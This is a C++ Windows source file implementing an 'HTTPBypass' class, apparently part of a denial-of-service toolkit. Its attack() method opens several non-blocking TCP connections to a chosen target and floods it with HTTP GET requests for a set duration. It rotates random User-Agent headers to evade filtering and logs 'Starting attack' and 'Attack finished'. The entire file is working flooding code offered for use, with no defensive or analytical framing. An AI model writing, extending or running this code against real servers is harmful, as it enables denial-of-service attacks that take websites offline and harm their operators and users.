#include "HTTPBypass.h"
#include "UserAgents.h"
#include <iostream>
#include <chrono>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <random>
#include <windows.h>
#include <vector>
#include <thread>
#include <mutex>

#pragma comment(lib, "ws2_32.lib")

HTTPBypass::HTTPBypass(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}

void HTTPBypass::attack() {
    std::cerr << "Starting attack on " << target << ":" << port << " for " << duration << " seconds." << std::endl;

    // Set up server address information
    struct addrinfo hints {}, * result;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;       // IPv4
    hints.ai_socktype = SOCK_STREAM; // TCP
    hints.ai_protocol = IPPROTO_TCP; // TCP protocol

    // Resolve the domain name into an IP address
    int addrResult = getaddrinfo(target.c_str(), nullptr, &hints, &result);
    if (addrResult != 0) {
        std::cerr << "getaddrinfo failed: " << WSAGetLastError() << std::endl;
        return;
    }

    sockaddr_in server_addr{};
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(port);
    server_addr.sin_addr = ((struct sockaddr_in*)result->ai_addr)->sin_addr;

    freeaddrinfo(result);  // Free the address info structure

    auto start_time = std::chrono::steady_clock::now();
    std::vector<SOCKET> sockets;

    // Open connections and send requests
    for (int i = 0; i < 5; ++i) {
        SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET) {
            std::cerr << "Socket creation failed: " << WSAGetLastError() << std::endl;
            continue;
        }

        u_long mode = 1; // Non-blocking mode
        ioctlsocket(sock, FIONBIO, &mode);

        int connect_result = connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr));
        if (connect_result == SOCKET_ERROR) {
            int error = WSAGetLastError();
            if (error != WSAEWOULDBLOCK && error != WSAEINPROGRESS) {
                std::cerr << "Connection error: " << error << std::endl;
                closesocket(sock);
                continue;
            }
        }
        sockets.push_back(sock);
    }

    fd_set writeSet;
    timeval timeout;
    timeout.tv_sec = 0;
    timeout.tv_usec = 10000; // 10ms

    // Send requests on all open connections until the duration expires
    while (std::chrono::duration_cast<std::chrono::seconds>(std::chrono::steady_clock::now() - start_time).count() < duration) {
        FD_ZERO(&writeSet);

        // Protect access to sockets while iterating
        {
            for (auto sock : sockets) {
                if (sock != INVALID_SOCKET) {
                    FD_SET(sock, &writeSet);
                }
            }
        }

        select(0, nullptr, &writeSet, nullptr, &timeout);

        {
            for (auto& sock : sockets) {
                if (FD_ISSET(sock, &writeSet)) {
                    // Get a random User-Agent for this request
                    std::string user_agent = GetUserAgent();

                    // HTTP request with headers
                    std::string http_request = "GET / HTTP/1.1\r\n"
                        "Host: " + target + "\r\n"
                        "User-Agent: " + user_agent + "\r\n"
                        "Accept: */*\r\n"
                        "Accept-Encoding: gzip, deflate, br\r\n"
                        "Accept-Language: en-US,en;q=0.5\r\n"
                        "Pragma: no-cache\r\n"
                        "Connection: Keep-Alive\r\n\r\n";

                    int send_result = send(sock, http_request.c_str(), http_request.size(), 0);
                    if (send_result == SOCKET_ERROR) {
                        std::cerr << "Send failed: " << WSAGetLastError() << std::endl;
                        shutdown(sock, SD_BOTH); // Gracefully shutdown the socket before closing
                        closesocket(sock);
                        sock = INVALID_SOCKET;
                    }
                }
            }

            // Clean up invalid sockets (periodically)
            sockets.erase(
                std::remove_if(sockets.begin(), sockets.end(), [](SOCKET sock) { return sock == INVALID_SOCKET; }),
                sockets.end()
            );
        }
    }

    // Close all connections after the attack ends
    {
        for (auto sock : sockets) {
            if (sock != INVALID_SOCKET) {
                shutdown(sock, SD_BOTH); // Gracefully shutdown the socket
                closesocket(sock);
            }
        }
    }

    std::cerr << "Attack finished." << std::endl;
}
